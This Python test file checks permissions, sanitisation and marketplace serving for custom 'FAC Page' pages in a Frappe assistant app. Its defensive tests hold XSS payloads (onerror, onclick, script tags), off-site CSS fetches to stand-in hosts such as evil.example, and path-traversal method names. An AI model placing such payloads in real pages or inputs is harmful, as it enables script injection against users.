    def test_get_document_reads_a_personal_page_only_for_its_owner_or_a_system_manager(self):
        # A System Manager may read the record as data, as in the Desk form; get_page, which
        # renders it, still refuses them (see above).
        name = self._build(self._desk_user("fac-page-get"))

        self._act_as(self._desk_user("fac-page-get-peer"))
        self.assertFalse(DocumentGet().execute({"doctype": "FAC Page", "name": name}).get("success"))

        self._act_as(self._desk_user("fac-page-get-sysman", roles=("System Manager",)))
        self.assertTrue(DocumentGet().execute({"doctype": "FAC Page", "name": name}).get("success"))

    def test_a_system_user_builds_a_page_through_create_document(self):
        user = self._desk_user("fac-page-tool-builder")
        self._act_as(user)

        result = DocumentCreate().execute(
            {"doctype": "FAC Page", "data": {"title": "Tool", "slug": "tool-page", "html": "<p>x</p>"}}
        )

        self.assertTrue(result.get("success"), result)
        self.assertEqual(result["name"], f"tool-page-{_owner_tag(user)}")


class TestPageFormatSettings(BaseAssistantTest):
    """get_page serves the site's settings for a page's frappe.format, and nothing of the user's."""

    KEYS = {
        "number_format",
        "currency",
        "currency_precision",
        "float_precision",
        "date_format",
        "time_format",
        "hide_currency_symbol",
        "rounding_method",
        "use_number_format_from_currency",
        "currencies",
    }

    def tearDown(self):
        # nosemgrep: frappe-setuser — restores the session the tests below switched away from
        frappe.set_user("Administrator")
        super().tearDown()

    def _open_as_reader(self) -> dict:
        slug = _insert_shared_page(published=1, roles=("Report Manager",))
        user = self.make_throwaway_user("fac-page-format", roles=("Report Manager",))
        # nosemgrep: frappe-setuser — test acts as a non-Administrator inside the test transaction
        frappe.set_user(user)
        return get_page(slug)

    def _currency(self, code: str, enabled: int, **fields) -> None:
        # Production: a System Manager adds a currency, or enables one, in the Currency list.
        if frappe.db.exists("Currency", code):
            frappe.db.set_value("Currency", code, {"enabled": enabled, **fields})
        else:
            frappe.get_doc(
                {"doctype": "Currency", "currency_name": code, "enabled": enabled, **fields}
            ).insert(ignore_permissions=True)

    def test_get_page_serves_the_sites_format_settings(self):
        # Production: saving System Settings writes each field as a site default
        # (SystemSettings.set_defaults), and Global Defaults writes the default currency.
        frappe.db.set_default("number_format", "#.###,##")
        frappe.db.set_default("date_format", "mm/dd/yyyy")
        frappe.db.set_default("currency", "ZZA")

        settings = self._open_as_reader()["format_settings"]

        self.assertEqual(set(settings), self.KEYS)
        self.assertEqual(settings["number_format"], "#.###,##")
        self.assertEqual(settings["date_format"], "mm/dd/yyyy")
        self.assertEqual(settings["currency"], "ZZA")

    def test_get_page_says_what_faco_may_not_see(self):
        # The screenshot looks without asking only when the page shows nothing on this list.
        withheld = self._open_as_reader()["withheld"]

        self.assertIn("iban", withheld["fields"])

    def test_a_users_own_defaults_are_left_out(self):
        frappe.db.set_default("number_format", "#,###.##")
        frappe.db.set_default("currency", "ZZA")
        slug = _insert_shared_page(published=1, roles=("Report Manager",))
        user = self.make_throwaway_user("fac-page-format-own", roles=("Report Manager",))
        # Production: a user's own defaults (Session Defaults, User Permissions) are kept under
        # the user in the same DefaultValue table, and Desk merges them over the site's.
        frappe.defaults.set_user_default("number_format", "#'###.##", user)
        frappe.defaults.set_user_default("currency", "ZZB", user)
        # nosemgrep: frappe-setuser — test acts as a non-Administrator inside the test transaction
        frappe.set_user(user)

        settings = get_page(slug)["format_settings"]

        self.assertEqual(settings["number_format"], "#,###.##")
        self.assertEqual(settings["currency"], "ZZA")

    def test_only_enabled_currencies_with_what_the_formatter_reads(self):
        self._currency(
            "ZZA", 1, symbol="Z$", symbol_on_right=1, number_format="#.###,##", fraction_units=1000
        )
        self._currency("ZZB", 0, symbol="ZB")

        currencies = self._open_as_reader()["format_settings"]["currencies"]

        self.assertEqual(
            currencies["ZZA"],
            {"symbol": "Z$", "symbol_on_right": 1, "number_format": "#.###,##", "fraction_units": 1000},
        )
        self.assertNotIn("ZZB", currencies)

    def test_the_settings_are_the_same_for_every_user(self):
        slug = _insert_shared_page(published=1, roles=("Report Manager",))
        served = []
        for prefix in ("fac-page-format-a", "fac-page-format-b"):
            # nosemgrep: frappe-setuser — test acts as each reader inside the test transaction
            frappe.set_user(self.make_throwaway_user(prefix, roles=("Report Manager",)))
            served.append(get_page(slug)["format_settings"])

        self.assertEqual(served[0], served[1])
        self.assertEqual(served[0], page_format_settings())


class TestIsPageApiMethod(BaseAssistantTest):
    """A personal page may be allowed to call a method again only when this says it is a page API."""

    # Frappe builds this map from Server Scripts of type API (server_script_utils); a site reaches it
    # by saving one. The map is stood in for so the test does not depend on server scripts being on.
    # Its keys are whatever the scripts were named, so a name that is not a plain one is listed too:
    # the endpoint must refuse it by its shape, not by its absence.
    SCRIPT_MAP = {"_api": {"fac_page_feed": "Fac Page Feed", "a/b": "Odd", "frappe.client.insert": "Shadow"}}

    def _check(self, method, hooks=None):
        script_map = patch(
            "frappe.core.doctype.server_script.server_script_utils.get_server_script_map",
            autospec=True,
            return_value=self.SCRIPT_MAP,
        )
        with script_map, patch.object(frappe, "get_hooks", autospec=True, return_value=hooks or {}):
            return is_page_api_method(method)

    def test_a_server_script_api_method_is_one(self):
        self.assertIs(self._check("fac_page_feed"), True)

    def test_a_name_with_no_server_script_is_not(self):
        self.assertIs(self._check("sales_feed"), False)

    def test_a_remapped_name_is_not(self):
        # override_whitelisted_methods runs before the Server Script lookup (frappe/handler.py).
        hooks = {"fac_page_feed": ["some_app.api.feed"]}
        self.assertIs(self._check("fac_page_feed", hooks), False)

    def test_anything_but_a_plain_name_is_not(self):
        for method in ("frappe.client.insert", "x%2e..%2fsavedocs", "a/b", "a?cmd=x", "../x", ""):
            self.assertIs(self._check(method), False, method)


class TestListPages(BaseAssistantTest):
    """The Pages menu lists exactly the pages the session user may open."""

    def tearDown(self):
        # nosemgrep: frappe-setuser — restores the session the tests above switched away from
        frappe.set_user("Administrator")
        super().tearDown()

    def _desk_user(self, prefix: str, roles: tuple = ("Report Manager",)) -> str:
        return self.make_throwaway_user(prefix, roles=roles)

    def _act_as(self, user: str) -> None:
        # nosemgrep: frappe-setuser — test acts as a non-Administrator inside the test transaction
        frappe.set_user(user)

    def _build_personal(self, user: str, slug: str, **fields) -> str:
        # Production: FACO's create_document inserts a personal page as the session user.
        self._act_as(user)
        doc = frappe.get_doc(
            {"doctype": "FAC Page", "title": f"Mine {slug}", "slug": slug, "html": "<p>x</p>", **fields}
        )
        doc.insert()
        return doc.name

    def _build_shared(self, slug: str, published: int = 1, roles: tuple = (), **fields) -> str:
        # Production: a System Manager shares a page and publishes it through an approval card.
        self._act_as("Administrator")
        fields = {"title": f"Team {slug}", "script": "", "style": "", **fields}
        return _insert_shared_page(published, roles, slug=slug, **fields)

    def _item(self, user: str, name: str) -> dict:
        self._act_as(user)
        return next(page for page in list_pages() if page["name"] == name)

    def test_a_page_lists_its_description(self):
        user = self._desk_user("fac-list-desc")
        name = self._build_personal(user, self._slug("desc"), description="Overdue invoices")
        self.assertEqual(self._item(user, name)["description"], "Overdue invoices")

    def test_the_owner_manages_their_personal_page(self):
        user = self._desk_user("fac-list-own")
        item = self._item(user, self._build_personal(user, self._slug("own")))
        self.assertEqual((item["can_manage"], item["can_share"]), (True, False))

    def test_a_system_manager_may_share_their_personal_page(self):
        item = self._item("Administrator", self._build_personal("Administrator", self._slug("sm-own")))
        self.assertEqual((item["can_manage"], item["can_share"]), (True, True))

    def test_a_shared_page_is_managed_by_system_managers_only(self):
        name = self._build_shared(self._slug("team"), roles=("Report Manager",))
        reader = self._item(self._desk_user("fac-list-reader"), name)
        self.assertEqual((reader["can_manage"], reader["can_share"]), (False, False))
        self.assertTrue(self._item("Administrator", name)["can_manage"])

    def test_a_preview_is_the_sanitised_html_without_script(self):
        html = '<div class="mk-card"><span>A</span><b>B</b><img src="x" onerror="alert(1)"></div>'
        item = self._item("Administrator", self._build_shared(self._slug("pv"), html=html, script="go()"))
        self.assertIn("mk-card", item["preview_html"])
        self.assertNotIn("onerror", item["preview_html"])
        self.assertNotIn("script", item)
        self.assertNotIn("html", item)

    def test_a_personal_preview_drops_off_site_urls_as_get_page_does(self):
        # The preview frame's CSP blocks fetches; the html is cleaned as get_page serves it too.
        user = self._desk_user("fac-list-url")
        html = (
            '<div class="mk-card"><span style="background:url(https://evil.example/x)">A</span><b>B</b></div>'
        )
        item = self._item(user, self._build_personal(user, self._slug("url"), html=html))
        self.assertNotIn("evil.example", item["preview_html"])
        self.assertIn("mk-card", item["preview_html"])

    def test_a_page_built_by_its_script_has_no_preview(self):
        user = self._desk_user("fac-list-empty")
        item = self._item(user, self._build_personal(user, self._slug("empty"), html='<div id="root"></div>'))
        self.assertEqual((item["preview_html"], item["preview_style"]), (None, None))

    def test_an_empty_skeleton_has_no_preview(self):
        # fac_page.md's own reference: a card and a table the script fills, so nothing to show.
        html = '<div class="mk-page"><div class="mk-card"><table class="mk-table" id="tasks"></table></div></div>'
        item = self._item(
            "Administrator", self._build_personal("Administrator", self._slug("skel"), html=html)
        )
        self.assertIsNone(item["preview_html"])

    def test_a_preview_whose_cleaned_html_outgrows_the_cap_is_dropped(self):
        from frappe_assistant_core.api.fac_page import MAX_PREVIEW_HTML

        # Cleaning adds markup, so html just under the cap can come out over it.
        unit = "<p class=a><b>x</b></p>"  # cleaned as <p class="a">, two characters longer
        html = unit * (MAX_PREVIEW_HTML // len(unit))
        self.assertLessEqual(len(html), MAX_PREVIEW_HTML)
        user = self._desk_user("fac-list-grow")
        item = self._item(user, self._build_personal(user, self._slug("grow"), html=html))
        self.assertIsNone(item["preview_html"])

    def test_a_page_with_an_oversized_style_has_no_preview(self):
        from frappe_assistant_core.api.fac_page import MAX_PREVIEW_STYLE

        html = '<div class="mk-card"><span>A</span><b>B</b></div>'
        style = ".mk-card { color: teal; }\n" * (MAX_PREVIEW_STYLE // 20)
        item = self._item("Administrator", self._build_shared(self._slug("css"), html=html, style=style))
        self.assertEqual((item["preview_html"], item["preview_style"]), (None, None))

    def test_an_oversized_page_has_no_preview(self):
        user = self._desk_user("fac-list-big")
        item = self._item(user, self._build_personal(user, self._slug("big"), html="<p>x</p>" * 20000))
        self.assertIsNone(item["preview_html"])

    def _slug(self, base: str) -> str:
        return f"{base}-{frappe.generate_hash(length=6).lower()}"

    def _names(self, user: str) -> list[str]:
        self._act_as(user)
        return [page["name"] for page in list_pages()]

    def test_lists_own_personal_pages_not_others(self):
        user_a = self._desk_user("fac-list-a")
        user_b = self._desk_user("fac-list-b")
        a_page = self._build_personal(user_a, self._slug("a-page"))
        b_page = self._build_personal(user_b, self._slug("b-page"))

        names = self._names(user_a)

        self.assertIn(a_page, names)
        self.assertNotIn(b_page, names)

    def test_lists_shared_pages_by_role(self):
        shared = self._build_shared(self._slug("role-page"), roles=("Report Manager",))
        with_role = self._desk_user("fac-list-role", roles=("Report Manager",))
        without_role = self._desk_user("fac-list-norole", roles=("Workspace Manager",))

        self.assertIn(shared, self._names(with_role))
        self.assertNotIn(shared, self._names(without_role))

    def test_drafts_only_for_system_manager(self):
        draft = self._build_shared(self._slug("draft-page"), published=0, roles=("Report Manager",))
        member = self._desk_user("fac-list-draft-member", roles=("Report Manager",))

        self.assertNotIn(draft, self._names(member))

        self._act_as("Administrator")
        row = next(page for page in list_pages() if page["name"] == draft)
        self.assertIs(row["draft"], True)
        self.assertEqual(row["visibility"], "Shared")
        self.assertIs(row["owner_is_me"], True)
        self.assertIsInstance(row["modified"], str)

    def test_shared_row_carries_its_roles_sorted_and_personal_row_has_none(self):
        shared = self._build_shared(self._slug("roles-row"), roles=("Report Manager", "Desk User"))
        user = self._desk_user("fac-list-roles", roles=("Report Manager",))
        personal = self._build_personal(user, self._slug("roles-mine"))

        rows = {page["name"]: page for page in list_pages()}

        self.assertEqual(rows[shared]["roles"], ["Desk User", "Report Manager"])
        self.assertEqual(rows[personal]["roles"], [])
        for row in rows.values():
            self.assertNotIn("html", row)
            self.assertNotIn("script", row)

    def test_never_returns_a_page_get_page_refuses(self):
        user = self._desk_user("fac-list-consistent", roles=("Report Manager",))
        other = self._desk_user("fac-list-consistent-other", roles=("Report Manager",))
        self._build_personal(user, self._slug("mine"))
        self._build_personal(other, self._slug("theirs"))
        self._build_shared(self._slug("open-shared"), roles=("Report Manager",))
        self._build_shared(self._slug("closed-shared"), roles=("Workspace Manager",))
        self._build_shared(self._slug("draft-shared"), published=0, roles=("Report Manager",))

        for viewer in (user, other, "Administrator"):
            for name in self._names(viewer):
                self.assertTrue(can_open_page(name, viewer), f"{viewer} cannot open {name}")

    def test_own_personal_first_then_shared_newest_first(self):
        user = self._desk_user("fac-list-order")
        p_old = self._build_personal(user, self._slug("p-old"))
        p_new = self._build_personal(user, self._slug("p-new"))
        s_old = self._build_shared(self._slug("s-old"), roles=("Report Manager",))
        s_new = self._build_shared(self._slug("s-new"), roles=("Report Manager",))
        # Production reaches distinct `modified` values by editing pages at different times.
        for name, stamp in (
            (p_old, "2026-01-01 10:00:00"),
            (p_new, "2026-01-02 10:00:00"),
            (s_old, "2026-01-03 10:00:00"),
            (s_new, "2026-01-04 10:00:00"),
        ):
            frappe.db.set_value("FAC Page", name, "modified", stamp, update_modified=False)

        built = [p_new, p_old, s_new, s_old]
        # The dev site may hold other shared pages; only the order of these four is under test.
        self.assertEqual([name for name in self._names(user) if name in built], built)

    def test_guest_is_refused(self):
        self._act_as("Guest")
        with self.assertRaises(frappe.PermissionError):
            list_pages()


class TestReportAccess(BaseAssistantTest):
    """report_access, which a page asks before running a report, so Desk never opens its
    "Not permitted" dialog over the page."""

    # A frappe-core report open to System Managers only, so these run without ERPNext.
    REPORT = "Permitted Documents For User"

    def test_report_access_allows_a_report_the_user_may_run(self):
        self.assertEqual(report_access([self.REPORT]), {self.REPORT: True})

    def test_report_access_refuses_a_report_outside_the_users_roles(self):
        # A Desk user without System Manager, the way a BU team member opens a finance page.
        user = self.make_throwaway_user("report-access", roles=("Report Manager",))
        # nosemgrep: frappe-setuser — test acts as a non-Administrator inside the test transaction
        frappe.set_user(user)
        self.assertEqual(report_access([self.REPORT]), {self.REPORT: False})

    def test_report_access_refuses_a_missing_report(self):
        self.assertEqual(report_access(["No Such Report"]), {"No Such Report": False})

    def test_report_access_reads_names_sent_as_json(self):
        # A GET request carries the list as a JSON string.
        self.assertEqual(report_access(json.dumps([self.REPORT])), {self.REPORT: True})

    def test_report_access_caps_the_names_it_checks(self):
        with self.assertRaises(frappe.ValidationError):
            report_access([f"R{i}" for i in range(21)])

    def test_report_access_refuses_guest(self):
        # nosemgrep: frappe-setuser — an anonymous request runs as Guest
        frappe.set_user("Guest")
        with self.assertRaises(frappe.PermissionError):
            report_access([self.REPORT])


class TestFACPageDocTypes(BaseAssistantTest):
    """A page records the doctypes it reads or writes, so FACO reuses them when it changes the page."""

    def tearDown(self):
        # nosemgrep: frappe-setuser — restores the session the tests above switched away from
        frappe.set_user("Administrator")
        super().tearDown()

    def _personal(self, **fields) -> str:
        # Production: FACO's create_document inserts a personal page as a Desk user.
        user = self.make_throwaway_user("fac-doctypes", roles=("Report Manager",))
        # nosemgrep: frappe-setuser — test acts as a non-Administrator inside the test transaction
        frappe.set_user(user)
        doc = frappe.get_doc(
            {
                "doctype": "FAC Page",
                "title": "Review",
                "slug": f"review-{frappe.generate_hash(length=6).lower()}",
                "html": "<p>x</p>",
                **fields,
            }
        )
        doc.insert()
        return doc.name

    def test_a_page_records_the_doctypes_it_uses(self):
        name = self._personal(doctypes=[{"doctype_link": "ToDo"}, {"doctype_link": "Note"}])
        recorded = [row.doctype_link for row in frappe.get_doc("FAC Page", name).doctypes]
        self.assertEqual(recorded, ["ToDo", "Note"])

    def test_a_page_cannot_record_a_doctype_that_does_not_exist(self):
        with self.assertRaises(frappe.LinkValidationError):
            self._personal(doctypes=[{"doctype_link": "No Such DocType"}])

    def test_deleting_a_page_leaves_its_doctypes_and_records(self):
        name = self._personal(doctypes=[{"doctype_link": "ToDo"}])
        todo = frappe.get_doc({"doctype": "ToDo", "description": "kept"}).insert()
        frappe.delete_doc("FAC Page", name)
        self.assertTrue(frappe.db.exists("DocType", "ToDo"))
        self.assertTrue(frappe.db.exists("ToDo", todo.name))


class TestMyRoles(BaseAssistantTest):
    """my_roles, which a page asks to show Edit only to a unit's team."""

    def tearDown(self):
        # nosemgrep: frappe-setuser — restores the session the tests above switched away from
        frappe.set_user("Administrator")
        super().tearDown()

    def test_my_roles_lists_only_the_viewers_own_roles(self):
        user = self.make_throwaway_user("fac-my-roles", roles=("Report Manager",))
        # nosemgrep: frappe-setuser — test acts as a non-Administrator inside the test transaction
        frappe.set_user(user)
        roles = my_roles()
        self.assertIn("Report Manager", roles)
        self.assertNotIn("System Manager", roles)

    def test_my_roles_refuses_guest(self):
        # nosemgrep: frappe-setuser — an anonymous request runs as Guest
        frappe.set_user("Guest")
        with self.assertRaises(frappe.PermissionError):
            my_roles()


def _unit_editor_template() -> str:
    """The Before Save Server Script fac_page.md gives FACO, exactly as written there."""
    path = os.path.join(
        os.path.dirname(frappe.get_app_path("frappe_assistant_core")), "docs", "skills", "fac_page.md"
    )
    with open(path, encoding="utf-8") as f:
        text = f.read()
    start = text.index("```python", text.index("Before Save Server Script")) + len("```python")
    return textwrap.dedent(text[start : text.index("```", start)]).strip()


class TestUnitEditorTemplate(BaseAssistantTest):
    """The skill's Server Script runs in Frappe's sandbox and keeps a unit's record to its team."""

    def tearDown(self):
        # nosemgrep: frappe-setuser — restores the session the tests above switched away from
        frappe.set_user("Administrator")
        super().tearDown()

    def _run(self, user: str):
        from frappe.utils.safe_exec import safe_exec

        # The site has no Business Unit doctype; production reaches this lookup when a unit
        # update is saved and reads the unit's editor_role.
        real = frappe.db.get_value

        def unit_role(doctype, *args, **kwargs):
            return "Unit A Editor" if doctype == "Business Unit" else real(doctype, *args, **kwargs)

        # nosemgrep: frappe-setuser — the script runs as the user saving the record
        frappe.set_user(user)
        # Production runs it on a bench whose common_site_config sets server_script_enabled; CI's
        # bench does not, and safe_exec refuses to run anything there.
        enabled = patch("frappe.utils.safe_exec.is_safe_exec_enabled", return_value=True)
        with enabled, patch.object(frappe.db, "get_value", autospec=True, side_effect=unit_role):
            safe_exec(_unit_editor_template(), _locals={"doc": frappe._dict(business_unit="Unit A")})

    def test_someone_outside_the_unit_is_refused(self):
        user = self.make_throwaway_user("fac-unit-out", roles=("Report Manager",))
        with self.assertRaises(frappe.ValidationError) as caught:
            self._run(user)
        self.assertIn("Only this business unit's team", str(caught.exception))

    def test_the_units_team_may_save(self):
        if not frappe.db.exists("Role", "Unit A Editor"):
            frappe.get_doc({"doctype": "Role", "role_name": "Unit A Editor", "desk_access": 1}).insert()
        self._run(self.make_throwaway_user("fac-unit-in", roles=("Unit A Editor",)))

    def test_a_system_manager_may_save(self):
        self._run("Administrator")


class TestMarketplacePageServing(MarketplaceInstallCase):
    """A marketplace page runs framed within its stored manifest, and only as its pack shipped it."""

    def published(self, html=None, style=None) -> str:
        files = self.pack_files()
        if html is not None:
            files[PAGE_DIR + "index.html"] = html.encode()
        if style is not None:
            files[PAGE_DIR + "style.css"] = style.encode()
        self.install(roles=["System Manager"], files=files)
        # An admin publishes the installed page from Desk, which the marketplace lock allows.
        page = self.page()
        page.published = 1
        page.save()
        return page.name

    def assert_refused(self, name: str, message: str) -> None:
        with self.assertRaises(frappe.PermissionError) as caught:
            get_page(name)
        self.assertIn(message, str(caught.exception))

    def test_marketplace_page_runs_in_frame_with_manifest(self):
        name = self.published()
        served = get_page(name)
        self.assertEqual(served["runs_in"], "frame")
        self.assertEqual(served["manifest"], frappe.parse_json(self.page().manifest))
        self.assertEqual(served["manifest"]["reads"], ["ToDo"])
        self.assertEqual(served["script"], self.page().script)

    def test_local_shared_page_runs_in_realm(self):
        served = get_page(_insert_shared_page())
        self.assertEqual(served["runs_in"], "realm")
        self.assertNotIn("manifest", served)

    def test_no_site_config_manifest(self):
        name = _insert_shared_page()
        spike = {name: {"reads": ["ToDo"], "writes": [], "requires": {}}}
        with patch.dict(frappe.conf, {"fac_spike_manifests": spike}):
            served = get_page(name)
        self.assertEqual(served["runs_in"], "realm")
        self.assertNotIn("manifest", served)

    def test_hash_mismatch_refuses(self):
        name = self.published()
        # An admin's database edit or a direct SQL write reaches this: both skip the marketplace lock.
        frappe.db.set_value("FAC Page", name, "script", "alert('changed')")
        self.assert_refused(name, "This page was changed outside its marketplace pack and is not shown.")

    def test_blocked_pack_page_refuses(self):
        name = self.published()
        self.block(
            {"repo_url": self.added_url, "pack_id": "ops-basics", "commit": "c1", "reason": "Tq3c leak"}
        )
        self.assertEqual(self.status(self.page().marketplace_pack), "Blocked")
        self.assert_refused(name, "This page's pack was blocked: Tq3c leak")

    def test_page_whose_installed_pack_is_gone_refuses(self):
        name = self.published()
        # No route in the app leaves this: uninstall deletes the pack's pages first. A console
        # frappe.delete_doc(..., force=True) of the installed pack, which skips the link check, does.
        frappe.db.delete("FAC Installed Pack", self.page().marketplace_pack)
        self.assert_refused(name, "This page's marketplace pack is no longer installed")

    def test_marketplace_html_is_sanitised_like_personal(self):
        html = '<div id="board" onclick="steal()"><h2>Board</h2><p>Open</p></div><script>alert(1)</script>'
        style = (
            "@import url(https://example.invalid/x.css);"
            " #board { background: url(https://example.invalid/a.png); padding: 8px; }"
        )
        name = self.published(html=html, style=style)
        served = get_page(name)
        self.assertNotIn("<script", served["html"])
        self.assertNotIn("onclick", served["html"])
        self.assertIn("Board", served["html"])
        self.assertNotIn("example.invalid", served["style"])
        self.assertIn("padding", served["style"])
        listed = next(page for page in list_pages() if page["name"] == name)
        self.assertEqual(listed["origin"], "Marketplace")
        self.assertIn("padding", listed["preview_style"])
        self.assertNotIn("example.invalid", listed["preview_style"])

    def test_marketplace_draft_with_a_hash_mismatch_refuses(self):
        self.install(roles=["System Manager"])
        # An admin's database edit or a direct SQL write reaches this: both skip the marketplace lock.
        frappe.db.set_value("FAC Page", self.slug, "html", "<p>changed</p>")
        self.assert_refused(self.slug, "This page was changed outside its marketplace pack and is not shown.")

    def test_manifest_that_is_not_an_object_refuses(self):
        name = self.published()
        # No production route: install always stores an object and the hash covers it. Only a direct
        # database write of both the manifest and a matching content_hash reaches this.
        page = self.page()
        content = {field: page.get(field) for field in ("html", "script", "style")}
        frappe.db.set_value(
            "FAC Page",
            name,
            {"manifest": "[]", "content_hash": content_hash("FAC Page", {**content, "manifest": []})},
        )
        self.assert_refused(name, "This page's manifest is not valid, so the page is not shown.")

    def test_blocked_pack_page_without_a_reason_refuses(self):
        name = self.published()
        v1_page = frappe.db.get_value("FAC Page", name, "content_hash")
        # The block names the installed version's hash, so the catalogue's newer commit stays unblocked
        # and holds no reason.
        self.resync(self.pack_files(version="1.1.0", script="console.log('fixed');"), commit="c2")
        self.block({"repo_url": self.added_url, "pack_id": "ops-basics", "content_hash": v1_page})
        self.assert_refused(name, "This page's pack was blocked.")

    def test_page_whose_report_now_reads_a_denied_doctype_refuses(self):
        report = frappe.get_doc(
            {
                "doctype": "Report",
                "report_name": f"tq3c-todo-report-{frappe.generate_hash(length=6).lower()}",
                "ref_doctype": "ToDo",
                "report_type": "Report Builder",
                "is_standard": "No",
            }
        ).insert()
        files = self.pack_files(reads=["ToDo", report.name])
        self.install(roles=["System Manager"], files=files)
        page = self.page()
        page.published = 1
        page.save()
        self.assertEqual(get_page(page.name)["runs_in"], "frame")
        # An admin later points the custom report at another doctype from its Desk form.
        report.ref_doctype = "User"
        report.save()
        self.assert_refused(page.name, "reads User, which no page may read")

    def test_page_whose_stored_manifest_names_a_child_table_refuses(self):
        name = self.published()
        # Install refuses a child table now; a page installed before that rule, or a direct database
        # write of both the manifest and a matching content_hash, still holds one.
        page = self.page()
        manifest = frappe.parse_json(page.manifest)
        manifest["writes"].append({"method": "set_value", "doctype": "Block Module", "fields": ["module"]})
        content = {field: page.get(field) for field in ("html", "script", "style")}
        frappe.db.set_value(
            "FAC Page",
            name,
            {
                "manifest": json.dumps(manifest),
                "content_hash": content_hash("FAC Page", {**content, "manifest": manifest}),
            },
        )
        self.assert_refused(name, "Block Module is a child table")

    def test_page_whose_stored_manifest_names_a_now_denied_doctype_refuses(self):
        name = self.published()
        # A page installed before the denylist grew: the stored manifest still names Web Page.
        page = self.page()
        manifest = frappe.parse_json(page.manifest)
        manifest["writes"].append({"method": "set_value", "doctype": "Web Page", "fields": ["javascript"]})
        content = {field: page.get(field) for field in ("html", "script", "style")}
        frappe.db.set_value(
            "FAC Page",
            name,
            {
                "manifest": json.dumps(manifest),
                "content_hash": content_hash("FAC Page", {**content, "manifest": manifest}),
            },
        )
        self.assert_refused(name, "Web Page")

    def test_list_pages_drops_refused_marketplace_pages(self):
        name = self.published()
        self.assertIn(name, [page["name"] for page in list_pages()])
        # An admin's database edit or a direct SQL write reaches this: both skip the marketplace lock.
        frappe.db.set_value("FAC Page", name, "script", "alert('changed')")
        self.assertNotIn(name, [page["name"] for page in list_pages()])

    def test_list_pages_drops_a_blocked_packs_pages(self):
        name = self.published()
        self.block(
            {"repo_url": self.added_url, "pack_id": "ops-basics", "commit": "c1", "reason": "Tq3c leak"}
        )
        self.assertNotIn(name, [page["name"] for page in list_pages()])

    def test_list_pages_carries_origin(self):
        local = _insert_shared_page()
        name = self.published()
        origins = {page["name"]: page["origin"] for page in list_pages()}
        self.assertEqual((origins[local], origins[name]), ("Local", "Marketplace"))
